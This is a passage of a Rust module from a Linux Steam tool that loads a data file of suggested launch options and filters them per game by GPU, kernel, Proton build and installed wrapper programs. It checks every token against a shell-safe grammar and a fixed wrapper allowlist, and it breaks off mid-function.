//! Learned launch-option suggestions (ml/DESIGN.md).
//!
//! Reads the steamtrain-data table - an installed file the Core never writes -
//! and works out which of its suggestions apply to each installed game on this
//! machine. Read-only: accepting a suggestion is `steamtrain accept`, which
//! records it in config.json, and only `apply` ever writes Steam.
//!
//! The table is untrusted input whose tokens end up in a command Steam runs
//! through a shell. Every token is checked against the grammar the exporter
//! enforces (`safe_token`), and wrappers come only from `WRAPPERS` here, never
//! from the file. A token that fails is dropped, never repaired.

use std::collections::{BTreeMap, BTreeSet};
use std::path::{Path, PathBuf};
use std::time::{SystemTime, UNIX_EPOCH};

use serde_json::{Map, Value};

use crate::codes::{BlockedBy, DataStatus, Tier};
use crate::detect::{self, Display, GameFacts};
use crate::steam::{Game, Runtime};
use crate::sysinfo::{SystemProbe, SystemProfile};

/// The data-file format major this Core reads.
pub const FORMAT: u64 = 1;

/// Data older than this is still used, but reported as stale.
pub const STALE_DAYS: i64 = 120;

/// The only wrapper programs a suggestion may put before `%command%`, as exact
/// templates. `{placeholders}` need local values (display mode, core list) that
/// this Core does not detect yet, so suggestions carrying them are blocked.
pub const WRAPPERS: [&str; 5] = [
    "prime-run",
    "taskset -c {p_cores}",
    "gamescope -f -W {w} -H {h} -r {r} --",
    "gamemoderun",
    "mangohud",
];

/// Where a token goes in a launch-options string.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Position {
    /// `NAME=value`, before everything else.
    Env,
    /// A wrapper program, between the environment and `%command%`.
    Wrap,
    /// A game argument, after `%command%`.
    Arg,
}

impl Position {
    pub fn as_str(&self) -> &'static str {
        match self {
            Position::Env => "env",
            Position::Wrap => "wrap",
            Position::Arg => "arg",
        }
    }

    pub fn parse(text: &str) -> Option<Position> {
        match text {
            "env" => Some(Position::Env),
            "wrap" => Some(Position::Wrap),
            "arg" => Some(Position::Arg),
            _ => None,
        }
    }
}

// ------------------------------------------------------------------ tokens

/// True only for a token that is inert in a shell and already in canonical
/// form - the same grammar as `ml/features.py:safe_token`.
pub fn safe_token(position: Position, token: &str) -> bool {
    if position == Position::Wrap {
        return wrapper_rank(token).is_some();
    }
    let Some(words) = shlex::split(token) else {
        return false;
    };
    if words.is_empty() {
        return false;
    }
    match position {
        Position::Env => words.iter().all(|w| env_word(w)) && render_env(&words) == token,
        Position::Arg => words.iter().all(|w| arg_word(w)) && words.join(" ") == token,
        Position::Wrap => unreachable!("handled above"),
    }
}

/// The index in `WRAPPERS` of the template `token` is, either as written or
/// with its placeholders filled by local values: numbers for `{w}`, `{h}` and
/// `{r}`, a kernel CPU list for `{p_cores}`. Anything else is no wrapper.
pub fn wrapper_rank(token: &str) -> Option<usize> {
    let words: Vec<&str> = token.split(' ').collect();
    WRAPPERS.iter().position(|template| {
        let parts: Vec<&str> = template.split(' ').collect();
        parts.len() == words.len()
            && parts
                .iter()
                .zip(&words)
                .all(|(part, word)| part == word || fills(part, word))
    })
}

/// The program a wrapper token runs the game through: its first word.
pub fn wrapper_program(token: &str) -> Option<&str> {
    token.split(' ').next().filter(|word| !word.is_empty())
}

/// The program a token needs installed to work, and whether it is here.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Requires {
    pub program: String,
    pub installed: bool,
}

/// What `token` needs installed: a wrapper's program. Environment and
/// argument tokens run nothing of their own, so they need nothing.
pub fn requires(position: Position, token: &str, local: &Local) -> Option<Requires> {
    if position != Position::Wrap {
        return None;
    }
    let program = wrapper_program(token)?;
    Some(Requires {
        program: program.to_string(),
        installed: local.programs.contains(program),
    })
}

fn fills(placeholder: &str, word: &str) -> bool {
    let ok = |max: usize, allowed: &dyn Fn(u8) -> bool| {
        !word.is_empty() && word.len() <= max && word.bytes().all(allowed)
    };
    match placeholder {
        "{w}" | "{h}" | "{r}" => ok(5, &|b| b.is_ascii_digit()),
        "{p_cores}" => ok(64, &|b| b.is_ascii_digit() || b == b',' || b == b'-'),
        _ => false,
    }
}

/// `token` with its placeholders filled from local detection, or `None` while
/// any of them is still unknown.
pub fn fill(token: &str, local: &Local) -> Option<String> {
    let mut out = token.to_string();
    if let Some(d) = local.display {
        out = out
            .replace("{w}", &d.width.to_string())
            .replace("{h}", &d.height.to_string())
            .replace("{r}", &d.refresh.to_string());
    }
    if let Some(cores) = &local.cores {
        out = out.replace("{p_cores}", cores);
    }
    (!out.contains('{')).then_some(out)
}

/// `NAME=value` with a value free of `$ \` " ' \ % newline`: nothing the shell
/// would expand inside double quotes, and no `%` for Steam to substitute.
fn env_word(word: &str) -> bool {
    let Some((name, value)) = word.split_once('=') else {
        return false;
    };
    let mut chars = name.chars();
    let first_ok = chars
        .next()
        .is_some_and(|c| c.is_ascii_alphabetic() || c == '_');
    first_ok
        && chars.all(|c| c.is_ascii_alphanumeric() || c == '_')
        && !value
            .chars()
            .any(|c| matches!(c, '$' | '`' | '"' | '\'' | '\\' | '\n' | '%'))
}

fn plain_value(value: &str) -> bool {
    !value.is_empty()
        && value
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "_.,:/+=@-".contains(c))
}

/// Canonical form of NAME=value words: unquoted when plain, else in double quotes.
fn render_env(words: &[String]) -> String {
    words
        .iter()
        .map(|word| {
            let (name, value) = word.split_once('=').unwrap_or((word, ""));
            if plain_value(value) {
                format!("{name}={value}")
            } else {
                format!("{name}=\"{value}\"")
            }
        })
        .collect::<Vec<_>>()
        .join(" ")
}

/// `-flag`, `--flag` or `--flag=value`, with a plain value.
fn arg_word(word: &str) -> bool {
    let Some(rest) = word.strip_prefix("--").or_else(|| word.strip_prefix('-')) else {
        return false;
    };
    let (head, value) = match rest.split_once('=') {
        Some((head, value)) => (head, Some(value)),
        None => (rest, None),
    };
    let mut chars = head.chars();
    chars.next().is_some_and(|c| c.is_ascii_alphabetic())
        && chars.all(|c| c.is_ascii_alphanumeric() || "_.-".contains(c))
        && value.is_none_or(|v| {
            v.chars()
                .all(|c| c.is_ascii_alphanumeric() || "_.,:/+-".contains(c))
        })
}

/// True when `token`'s words appear, in order and whole, in `options`.
fn contains_token(options: &str, token: &str) -> bool {
    let have: Vec<&str> = options.split_whitespace().collect();
    let want: Vec<&str> = token.split_whitespace().collect();
    !want.is_empty()
        && have
            .windows(want.len())
            .any(|window| window == want.as_slice())
}

// ------------------------------------------------------------------ data

pub struct FlagSpec {
    pub kind: String,
    pub position: Position,
    /// The default token, when it passed the grammar.
    pub token: Option<String>,
    pub conflicts: Vec<String>,
    pub gate: Map<String, Value>,
    /// Sets of Proton's own option names; when every option of any one set is
    /// applied, this flag is redundant.
    pub proton_options: Vec<Vec<String>>,
}

/// One suggestion the data makes for a game and GPU key.
#[derive(Debug, Clone)]
pub struct Entry {
    pub flag: String,
    /// `None` only for an accepted flag the data no longer lists for the game.
    pub tier: Option<Tier>,
    pub p: f64,
    pub used: u64,
    pub reports: u64,
    pub since: Option<String>,
    pub token: String,
    pub mod_hint: Option<String>,
    /// "table" for a game the data has reports for, "cold-start" for a guess,
    /// "accepted" for an accepted flag the data no longer lists for the game.
    pub source: &'static str,
}

struct Cond {
    feature: String,
    op: String,
    value: Value,
}

struct Leaf {
    conds: Vec<Cond>,
    p: f64,
}

pub struct Data {
    pub path: PathBuf,
    pub data_through: String,
    pub flags: BTreeMap<String, FlagSpec>,
    games: Map<String, Value>,
    /// `{appid: {gpu_key: {bucket: [entries]}}}`: the `fix` entries scored for a
    /// Proton bucket (`proton_bucket`), only where they differ from the default
    /// row's. Popular (`perf`, `pref`) entries always come from the default row.
    /// Absent from older files, and ignored by older Cores.
    by_proton: Map<String, Value>,
    cold_start: BTreeMap<String, Vec<Leaf>>,
}

/// Search order for the data file: a source install's copy, then the package's.
/// When both exist the one with the newer `data_through` wins (`load_first`).
pub fn default_paths() -> Vec<PathBuf> {
    vec![
        crate::home().join(".local/share/steamtrain/suggestions.json"),
        PathBuf::from("/usr/share/steamtrain/suggestions.json"),
    ]
}

/// Days since 1970-01-01 for a proleptic Gregorian date (Hinnant's algorithm).
fn days_from_civil(y: i64, m: i64, d: i64) -> i64 {
    let y = if m <= 2 { y - 1 } else { y };
    let era = if y >= 0 { y } else { y - 399 } / 400;
    let yoe = y - era * 400;
    let mp = (m + 9) % 12;
    let doy = (153 * mp + 2) / 5 + d - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    era * 146_097 + doe - 719_468
}

fn parse_date(text: &str) -> Option<i64> {
    let mut parts = text.splitn(3, '-').map(|p| p.parse::<i64>().ok());
    let (y, m, d) = (parts.next()??, parts.next()??, parts.next()??);
    ((1..=12).contains(&m) && (1..=31).contains(&d)).then(|| days_from_civil(y, m, d))
}

/// Today, in days since the epoch.
pub fn today() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| (d.as_secs() / 86_400) as i64)
        .unwrap_or(0)
}

fn parse_flags(value: &Value) -> Option<BTreeMap<String, FlagSpec>> {
    let mut flags = BTreeMap::new();
    for (name, spec) in value.as_object()? {
        let position = Position::parse(spec.get("position")?.as_str()?)?;
        let token = spec
            .get("token")
            .and_then(Value::as_str)
            .filter(|t| safe_token(position, t))
            .map(str::to_string);
        let conflicts = match spec.get("conflicts") {
            Some(Value::Array(items)) => items
                .iter()
                .filter_map(|i| i.as_str().map(str::to_string))
                .collect(),
            _ => Vec::new(),
        };
        let proton_options = match spec.get("proton_options") {
            Some(Value::Array(sets)) => sets
                .iter()
                .map(strings_owned)
                .filter(|set| !set.is_empty())
                .collect(),
            _ => Vec::new(),
        };
        let gate = match spec.get("gate") {
            Some(Value::Object(map)) => map.clone(),
            None => Map::new(),
            Some(_) => return None,
        };
        flags.insert(
            name.clone(),
            FlagSpec {
                kind: spec.get("kind")?.as_str()?.to_string(),
                position,
                token,
                conflicts,
                gate,
                proton_options,
            },
        );
    }
    Some(flags)
}

fn parse_cold_start(value: Option<&Value>) -> Option<BTreeMap<String, Vec<Leaf>>> {
    let mut out = BTreeMap::new();
    let Some(value) = value else {
        return Some(out);
    };
    for (flag, spec) in value.as_object()? {
        let mut leaves = Vec::new();
        for leaf in spec.get("leaves")?.as_array()? {
            let mut conds = Vec::new();
            for cond in leaf.get("if")?.as_array()? {
                conds.push(Cond {
                    feature: cond.get("feature")?.as_str()?.to_string(),
                    op: cond.get("op")?.as_str()?.to_string(),
                    value: cond.get("value")?.clone(),
                });
            }
            leaves.push(Leaf {
                conds,
                p: leaf.get("p")?.as_f64()?,
            });
        }
        out.insert(flag.clone(), leaves);
    }
    Some(out)
}

/// Load one data file. `Err` names why it cannot be used.
pub fn load(path: &Path) -> Result<Data, DataStatus> {
    let text = std::fs::read_to_string(path).map_err(|_| DataStatus::Missing)?;
    let mut value: Value = serde_json::from_str(&text).map_err(|_| DataStatus::Invalid)?;
    drop(text);
    let object = value.as_object_mut().ok_or(DataStatus::Invalid)?;
    match object.get("format").and_then(Value::as_u64) {
        Some(FORMAT) => {}
        Some(_) => return Err(DataStatus::Unsupported),
        None => return Err(DataStatus::Invalid),
    }
    let data_through = object
        .get("data_through")
        .and_then(Value::as_str)
        .filter(|d| parse_date(d).is_some())
        .ok_or(DataStatus::Invalid)?
        .to_string();
    let flags = object
        .get("flags")
        .and_then(parse_flags)
        .ok_or(DataStatus::Invalid)?;
    // taken, not cloned: the two maps are most of the file
    let Some(Value::Object(games)) = object.remove("games") else {
        return Err(DataStatus::Invalid);
    };
    let by_proton = match object.remove("by_proton") {
        None => Map::new(),
        Some(Value::Object(rows)) => rows,
        Some(_) => return Err(DataStatus::Invalid),
    };
    let cold_start = parse_cold_start(object.get("cold_start")).ok_or(DataStatus::Invalid)?;
    Ok(Data {
        path: path.to_path_buf(),
        data_through,
        flags,
        games,
        by_proton,
        cold_start,
    })
}

/// The usable data file with the newest `data_through` among `paths`, and its
/// status. When none is usable, the status of the first one that exists says
/// why (`Missing` when none exists).
pub fn load_first(paths: &[PathBuf], today: i64) -> (Option<Data>, DataStatus) {
    let mut best: Option<Data> = None;
    let mut problem = DataStatus::Missing;
    for path in paths {
        match load(path) {
            Ok(data) => {
                let newer = best
                    .as_ref()
                    .is_none_or(|b| parse_date(&data.data_through) > parse_date(&b.data_through));
                if newer {
                    best = Some(data);
                }
            }
            Err(DataStatus::Missing) => {}
            Err(status) => {
                if problem == DataStatus::Missing {
                    problem = status;
                }
            }
        }
    }
    match best {
        Some(data) => {
            let age = today - parse_date(&data.data_through).unwrap_or(today);
            let status = if age > STALE_DAYS {
                DataStatus::Stale
            } else {
                DataStatus::Ok
            };
            (Some(data), status)
        }
        None => (None, problem),
    }
}

// ------------------------------------------------------------------ this machine

/// What the gates and cold-start rules may know about this machine.
#[derive(Debug, Clone)]
pub struct Local {
    /// 'nvidia' | 'amd' | 'intel' | 'unknown'; a Steam Deck is 'amd'.
    pub vendor: String,
    pub deck: bool,
    /// (major, minor) of the running kernel.
    pub kernel: Option<(u32, u32)>,
    /// 'wayland' | 'x11' | 'unknown'
    pub session: String,
    /// The table key: the vendor, or 'steamdeck'.
    pub gpu_key: String,
    /// Distro family, as ml/features.py:distro_family names it.
    pub distro: String,
    /// `features.cpu_class` of this CPU.
    pub cpu: Option<String>,
    /// `features.gpu_series` of this GPU, when its model name is known.
    pub series: Option<String>,
    /// The monitor's preferred mode, for gamescope's `-W -H -r`.
    pub display: Option<Display>,
    /// P-cores or the V-cache die, for `taskset -c`.
    pub cores: Option<String>,
    /// Steam runs as the Flatpak.
    pub flatpak: Option<bool>,
    /// The `WRAPPERS` programs found on PATH (`SystemProfile::has_program`).
    pub programs: BTreeSet<&'static str>,
}

/// ml/features.py:distro_family, which the cold-start rules test.
pub fn distro_family(os_name: &str) -> &'static str {
    let os = os_name.to_lowercase();
    const FAMILIES: [(&[&str], &str); 8] = [
        (&["steamos"], "steamos"),
        (&["bazzite", "nobara", "fedora", "ultramarine"], "fedora"),
        (
            &["arch", "cachyos", "endeavour", "manjaro", "garuda"],
            "arch",
        ),
        (
            &[
                "ubuntu",
                "mint",
                "pop!_os",
                "debian",
                "zorin",
                "elementary",
                "kubuntu",
                "neon",
                "tuxedo",
            ],
            "debian",
        ),
        (&["nixos"], "nixos"),
        (&["opensuse", "suse"], "suse"),
        (&["gentoo"], "gentoo"),
        (&["freedesktop sdk"], "flatpak-runtime"),
    ];
    FAMILIES
        .iter()
        .find(|(keys, _)| keys.iter().any(|k| os.contains(k)))
        .map_or("other", |(_, family)| family)
}

impl Local {
    pub fn from_profile(profile: &SystemProfile) -> Local {
        let deck = profile.distro.to_lowercase().contains("steamos");
        let mut numbers = profile
            .kernel
            .split(|c: char| !c.is_ascii_digit())
            .filter(|s| !s.is_empty())
            .map(|s| s.parse::<u32>().ok());
        let kernel = match (numbers.next().flatten(), numbers.next().flatten()) {
            (Some(major), Some(minor)) => Some((major, minor)),
            _ => None,
        };
        let vendor = if deck {
            "amd".to_string()
        } else {
            profile.gpu_vendor.clone()
        };
        Local {
            gpu_key: if deck {
                "steamdeck".to_string()
            } else {
                vendor.clone()
            },
            vendor,
            deck,
            kernel,
            session: profile.session.clone(),
            distro: distro_family(&profile.distro).to_string(),
            cpu: None,
            series: None,
            display: None,
            cores: None,
            flatpak: None,
            programs: WRAPPERS
                .iter()
                .filter_map(|template| wrapper_program(template))
                .filter(|program| profile.has_program(program))
                .collect(),
        }
    }

    /// `from_profile` plus what the suggestion data needs beyond the profile:
    /// CPU class, GPU series, monitor and core layout, and Flatpak Steam.
    pub fn detect(profile: &SystemProfile, probe: &dyn SystemProbe, steam_root: &Path) -> Local {
        let mut local = Local::from_profile(profile);
        local.cpu = detect::cpu_model(probe).map(|m| detect::cpu_class(&m).to_string());
        local.series = detect::gpu_series(&profile.gpu_name)
            .or_else(|| {
                // pci.ids names differ from ProtonDB's; trust only a family
                // they name, never the "other" a miss falls into.
                detect::gpu_pci_name(probe, &profile.gpu_vendor)
                    .and_then(|name| detect::gpu_series(&name))
                    .filter(|series| *series != "other")
            })
            .map(str::to_string);
        local.display = detect::display(probe);
        local.cores = detect::preferred_cores(probe);
        local.flatpak = Some(
            steam_root
                .to_string_lossy()
                .contains(".var/app/com.valvesoftware.Steam"),
        );
        local
    }

    /// Cold-start feature values this Core knows, for a game run with Proton
    /// `variant` whose files show `facts`. Anything else (release year, the
    /// anti-cheat's Linux status, compositor, driver) is unknown, and so is a
    /// fact detection could not settle; a leaf that tests an unknown value
    /// never matches.
    fn feature(&self, name: &str, variant: &str, facts: &GameFacts) -> Option<Value> {
        let flag = |b: bool| Value::from(if b { 1.0 } else { 0.0 });
        match name {
            "vendor" => Some(Value::from(self.vendor.as_str())),
            "distro" => Some(Value::from(self.distro.as_str())),
            "variant" => Some(Value::from(variant)),
            "cpu" => self.cpu.as_deref().map(Value::from),
            "series" => self.series.as_deref().map(Value::from),
            "flatpak" => self.flatpak.map(flag),
            "engine" => facts
                .engine
                .filter(|e| *e != detect::UNREAL_UNKNOWN)
                .map(Value::from),
            "proton_major" => facts.proton_major.map(Value::from),
            // Files can show an anti-cheat is there, never that none is.
            "has_ac" => facts.anti_cheat.map(|_| flag(true)),
            "deck" => Some(Value::from(if self.deck { 1.0 } else { 0.0 })),
            // ml/features.py encodes 6.9 as 6.09 and 6.14 as 6.14
            "kernel" => self
                .kernel
                .map(|(major, minor)| Value::from(major as f64 + minor as f64 / 100.0)),
            _ => None,
        }
    }
}

/// The Proton build family of a game's compat tool, as the data names it.
/// The data file's Proton bucket for a game's compat tool: `experimental`,
/// `ge<major>`, or None for official Proton (the default rows) and anything
/// else. Keep identical to `features.proton_bucket`.
pub fn proton_bucket(tool: Option<&str>) -> Option<String> {
    match proton_variant(tool) {
        "experimental" => Some("experimental".to_string()),
        "ge" => crate::detect::proton_major(tool).map(|major| format!("ge{}", major as u32)),
        _ => None,
    }
}

pub fn proton_variant(tool: Option<&str>) -> &'static str {
    let tool = tool.unwrap_or("").to_lowercase();
    if tool.is_empty() {
        "official"
    } else if tool.contains("ge-proton") || tool.contains("proton-ge") {
        "ge"
    } else if tool.contains("experimental") {
        "experimental"
    } else if tool.contains("proton") {
        "official"
    } else {
        "other"
    }
}

fn strings_owned(value: &Value) -> Vec<String> {
    strings(value).into_iter().map(str::to_string).collect()
}

fn strings(value: &Value) -> Vec<&str> {
    value
        .as_array()
        .map(|items| items.iter().filter_map(Value::as_str).collect())
        .unwrap_or_default()
}

fn parse_kernel(text: &str) -> Option<(u32, u32)> {
    let (major, minor) = text.split_once('.')?;
    Some((major.parse().ok()?, minor.parse().ok()?))
}

/// The first hard gate this flag fails on this machine, if any.
fn gate_failure(
    gate: &Map<String, Value>,
    local: &Local,
    variant: &str,
    facts: &GameFacts,
) -> Option<BlockedBy> {
    for (key, value) in gate {
        let blocked = match key.as_str() {
            "vendor" => {
                (!strings(value).contains(&local.vendor.as_str())).then_some(BlockedBy::GateVendor)
            }
            "min_kernel" => {
                let need = value.as_str().and_then(parse_kernel);
                match (need, local.kernel) {
                    (Some(need), Some(have)) if have >= need => None,
                    _ => Some(BlockedBy::GateKernel),
                }
            }
            "session" => (!strings(value).contains(&local.session.as_str()))
                .then_some(BlockedBy::GateSession),
            "deck" => (value.as_bool() != Some(local.deck)).then_some(BlockedBy::GateDeck),
            "proton_variant" => {
                (!strings(value).contains(&variant)).then_some(BlockedBy::GateProtonVariant)
            }
            // Unread binaries pass: only a game shown to lack the API is blocked.
            "api" => facts
                .apis
                .as_ref()
                .is_some_and(|apis| !strings(value).iter().any(|a| apis.contains(a)))
                .then_some(BlockedBy::GateApi),
            _ => Some(BlockedBy::GateUnknown),
        };
        if blocked.is_some() {
            return blocked;
        }
    }
    None
}

impl Data {
    /// The table's entries for a game and GPU key, with every token checked.
    /// With a Proton bucket the table scored differently, that bucket's `fix`
    /// entries and the default row's others; else the default row. None when
    /// the table has no row for the game at all (cold start).
    fn table_entries(
        &self,
        appid: &str,
        gpu_key: &str,
        bucket: Option<&str>,
    ) -> Option<Vec<Entry>> {
        let bucketed =
            bucket.and_then(|b| self.by_proton.get(appid)?.get(gpu_key)?.get(b)?.as_array());
        if bucketed.is_none() && !self.games.contains_key(appid) {
            return None;
        }
        let default = self
            .games
            .get(appid)
            .and_then(|game| game.get(gpu_key))
            .and_then(Value::as_array);
        let is_fix = |item: &&Value| {
            item.get("flag")
                .and_then(Value::as_str)
                .and_then(|flag| self.flags.get(flag))
                .is_some_and(|spec| spec.kind == "fix")
        };
        let items: Vec<&Value> = match bucketed {
            Some(mine) => mine
                .iter()
                .filter(is_fix)
                .chain(default.into_iter().flatten().filter(|item| !is_fix(item)))
                .collect(),
            None => default.into_iter().flatten().collect(),
        };
        let mut out = Vec::new();
        for item in items {
            let Some(entry) = self.entry(item) else {
                continue;
            };
            out.push(entry);
        }
        Some(out)
    }

    fn entry(&self, item: &Value) -> Option<Entry> {
        let flag = item.get("flag")?.as_str()?;
        let spec = self.flags.get(flag)?;
        let token = item.get("token")?.as_str()?;
        if !safe_token(spec.position, token) {
            return None;
        }
        Some(Entry {
            flag: flag.to_string(),
            tier: Some(Tier::parse(item.get("tier")?.as_str()?)?),
            p: item.get("p").and_then(Value::as_f64).unwrap_or(0.0),
            used: item.get("used").and_then(Value::as_u64).unwrap_or(0),
            reports: item.get("reports").and_then(Value::as_u64).unwrap_or(0),
            since: item
                .get("since")
                .and_then(Value::as_str)
                .map(str::to_string),
            token: token.to_string(),
            mod_hint: item.get("mod").and_then(Value::as_str).map(str::to_string),
            source: "table",
        })
    }

    /// Cold-start guesses for a game the table has no reports for: per flag, the
    /// first leaf whose every condition holds here. Never above `Possible`.
    fn cold_start_entries(&self, local: &Local, variant: &str, facts: &GameFacts) -> Vec<Entry> {
        let mut out = Vec::new();
        for (flag, leaves) in &self.cold_start {
            let Some(token) = self.flags.get(flag).and_then(|s| s.token.clone()) else {
                continue;
            };
            let hit = leaves.iter().find(|leaf| {
                leaf.conds.iter().all(|c| {
                    let Some(have) = local.feature(&c.feature, variant, facts) else {
                        return false;
                    };
                    match c.op.as_str() {
                        "==" => have.as_str().is_some() && have.as_str() == c.value.as_str(),
                        "!=" => have.as_str().is_some() && have.as_str() != c.value.as_str(),
                        "<=" => matches!((have.as_f64(), c.value.as_f64()), (Some(a), Some(b)) if a <= b),
                        ">" => matches!((have.as_f64(), c.value.as_f64()), (Some(a), Some(b)) if a > b),
                        _ => false,
                    }
                })
            });
            if let Some(leaf) = hit {
                out.push(Entry {
                    flag: flag.clone(),
                    tier: Some(Tier::Possible),
                    p: leaf.p,
                    used: 0,
                    reports: 0,
                    since: None,
                    token,
                    mod_hint: None,
                    source: "cold-start",
                });
            }
        }
        out
    }

    /// True when a suggestion for `appid` could hang on its graphics API, so
    /// reading its binaries is worth the time.
    pub fn needs_apis(&self, appid: &str, gpu_key: &str, tool: Option<&str>) -> bool {
        let gated = |flag: &str| {
            self.flags
                .get(flag)
                .is_some_and(|s| s.gate.contains_key("api"))
        };
        match self.table_entries(appid, gpu_key, proton_bucket(tool).as_deref()) {
            Some(entries) => entries.iter().any(|e| gated(&e.flag)),
            None => self.cold_start.keys().any(|f| gated(f)),
        }
    }

    /// True when the table has reports for `appid` (under any GPU key).
    pub fn has_game(&self, appid: &str) -> bool {
        self.games.contains_key(appid) || self.by_proton.contains_key(appid)
    }

    /// What `accept` stores for `flag` on `appid`, or why it cannot: the flag
    /// must be in the data with a safe token, pass its gates here, run only a
    /// program that is installed, have every placeholder filled from local
    /// detection, and not hook a mod into a game that ships anti-cheat.
    pub fn acceptable(
        &self,
        appid: &str,
        flag: &str,
        local: &Local,
        tool: Option<&str>,
        facts: &GameFacts,
    ) -> Result<(Position, String), BlockedBy> {
        let spec = self.flags.get(flag).ok_or(BlockedBy::UnknownFlag)?;
        if let Some(blocked) = gate_failure(&spec.gate, local, proton_variant(tool), facts) {
            return Err(blocked);
        }
        let (position, token, mod_hint) = self
            .token_for(appid, flag, local, tool)
            .ok_or(BlockedBy::UnknownFlag)?;
        if requires(position, &token, local).is_some_and(|r| !r.installed) {
            return Err(BlockedBy::NeedsProgram);
        }
        if let Some(blocked) = proton_check(spec, position, &token, facts) {
            return Err(blocked);
        }
        if mod_hint.is_some() && facts.anti_cheat.is_some() {
            return Err(BlockedBy::AntiCheat);
        }
        let token = fill(&token, local).ok_or(BlockedBy::NeedsLocalValue)?;
        Ok((position, token))
    }

    /// True when the data says `a` and `b` must not be used together.
    pub fn conflicting(&self, a: &str, b: &str) -> bool {
        let lists = |x: &str, y: &str| {
            self.flags
                .get(x)
                .is_some_and(|spec| spec.conflicts.iter().any(|c| c == y))
        };
        lists(a, b) || lists(b, a)
    }

    /// The token to accept for `flag` on `appid`: this GPU key's table entry
    /// (the game's Proton bucket, then the default rows), any other GPU key's,
    /// then the vocabulary default. Every one passed the grammar. Also returns
    /// the entry's `mod` label, if it has one.
    pub fn token_for(
        &self,
        appid: &str,
        flag: &str,
        local: &Local,
        tool: Option<&str>,
    ) -> Option<(Position, String, Option<String>)> {
        let spec = self.flags.get(flag)?;
        let bucket = proton_bucket(tool);
        let mut keys = vec![local.gpu_key.as_str()];
        keys.extend(["nvidia", "amd", "intel", "steamdeck"]);
        for key in keys {
            for b in [bucket.as_deref(), None] {
                let found = self
                    .table_entries(appid, key, b)
                    .and_then(|entries| entries.into_iter().find(|e| e.flag == flag));
                if let Some(entry) = found {
                    return Some((spec.position, entry.token, entry.mod_hint));
                }
            }
        }
        spec.token.clone().map(|t| (spec.position, t, None))
    }
}

/// Why the game's Proton makes this token pointless, if it does: the build
/// reads none of its words (all `PROTON_*` settings it never mentions), or it
/// (or Steam) already applies the flag, as Proton options or as the same
/// environment. A token with any word that still acts is never "ignored".
fn proton_check(
    spec: &FlagSpec,
    position: Position,
    token: &str,
    facts: &GameFacts,
) -> Option<BlockedBy> {
    if position != Position::Env {
        return None;
    }
    let words: Vec<&str> = token.split_ascii_whitespace().collect();
    if let Some(names) = &facts.proton_names {
        let unread = |word: &&str| {
            let name = word.split('=').next().unwrap_or(word);
            name.starts_with("PROTON_") && !names.contains(name)
        };
        if !words.is_empty() && words.iter().all(unread) {
            return Some(BlockedBy::ProtonIgnores);
        }
    }
    let by_option = facts.proton_applies.as_ref().is_some_and(|applied| {
        spec.proton_options
            .iter()
            .any(|set| set.iter().all(|o| applied.contains(o)))
    });
    let by_env = !words.is_empty() && words.iter().all(|w| facts.steam_env.contains(*w));
    (by_option || by_env).then_some(BlockedBy::ProtonApplies)
}

/// True when `flag` was accepted for a build of the game other than the one
/// installed now. False when either build is unknown.
fn game_updated(view: &GameView, flag: &str) -> bool {
    match (view.accepted.get(flag), &view.game.buildid) {
        (Some((_, _, Some(then))), Some(now)) => then != now,
        _ => false,
    }
}

/// One suggestion as the Core reports it.
#[derive(Debug, Clone)]
pub struct Suggestion {
    pub entry: Entry,
    pub kind: String,
    pub position: Position,
    pub blocked_by: Option<BlockedBy>,
    pub accepted: bool,
    /// Accepted for an earlier build of the game: it has updated since.
    pub game_updated: bool,
    /// The program a wrapper token runs the game through, and whether it is
    /// installed. None for a token that needs nothing installed.
    pub requires: Option<Requires>,
}

/// What `suggest` needs about one installed game.
pub struct GameView<'a> {
    pub game: &'a Game,
    /// Current LaunchOptions, one per Steam account.
    pub current: Vec<String>,
    /// The game's compat tool from config.vdf, if one is forced.
    pub tool: Option<&'a str>,
    /// Flags already accepted for this game, with the position and token
    /// accepted (what `apply` writes) and the game's build at the time.
    pub accepted: BTreeMap<String, (Position, String, Option<String>)>,
    /// What steamtrain would write for it now (baseline plus accepted), if it
    /// is not excluded.
    pub proposed: Option<String>,
    /// Engine, anti-cheat and Proton version, from the game's files and tool.
    pub facts: GameFacts,
}

/// The suggestions for one game, in tier then probability order, each either
/// applicable or carrying the first reason it is not. Proton games only: the
/// data is Proton reports, and its environment variables mean nothing to a
/// native build.
pub fn for_game(data: &Data, view: &GameView, local: &Local) -> Vec<Suggestion> {
    if view.game.runtime != Runtime::Proton {
        return Vec::new();
    }
    let variant = proton_variant(view.tool);
    let bucket = proton_bucket(view.tool);
    let mut entries = data
        .table_entries(&view.game.appid, &local.gpu_key, bucket.as_deref())
        .unwrap_or_else(|| data.cold_start_entries(local, variant, &view.facts));
    // An accepted flag the data no longer lists is still reported, and still
    // checked: it is written on every apply, so the user must see it stop
    // applying. It sorts first, with no tier.
    for (flag, (_, token, _)) in &view.accepted {
        if !entries.iter().any(|e| &e.flag == flag) {
            entries.push(Entry {
                flag: flag.clone(),
                tier: None,
                p: 0.0,
                used: 0,
                reports: 0,
                since: None,
                token: token.clone(),
                mod_hint: data
                    .token_for(&view.game.appid, flag, local, view.tool)
                    .and_then(|(_, _, hint)| hint),
                source: "accepted",
            });
        }
    }
    entries.sort_by(|a, b| a.tier.cmp(&b.tier).then(b.p.total_cmp(&a.p)));
    // Fill display and core placeholders first, so every check below sees the
    // token that would actually be written.
    // An accepted flag is checked as the token that is written for it.
    for entry in &mut entries {
        if let Some((_, token, _)) = view.accepted.get(&entry.flag) {
            entry.token = token.clone();
        } else if let Some(filled) = fill(&entry.token, local) {
            entry.token = filled;
        }
    }
    let in_options = |token: &str| {
        view.current
            .iter()
            .chain(view.proposed.iter())
            .any(|c| contains_token(c, token))
    };
    // What the game already runs with - set by hand, or accepted - claims its
    // conflict group before anything is chosen, whatever its score: a
    // suggestion must never put -dx12 next to a -dx11 that is already there.
    let mut chosen: BTreeSet<String> = entries
        .iter()
        .filter(|e| view.accepted.contains_key(&e.flag) || in_options(&e.token))
        .map(|e| e.flag.clone())
        .collect();
    let mut out = Vec::new();
    for entry in entries {
        let accepted = view.accepted.contains_key(&entry.flag);
        let Some(spec) = data.flags.get(&entry.flag) else {
            // accepted, but the data no longer knows the flag: still written,
            // and nothing here can check it
            let position = view
                .accepted
                .get(&entry.flag)
                .map_or(Position::Env, |a| a.0);
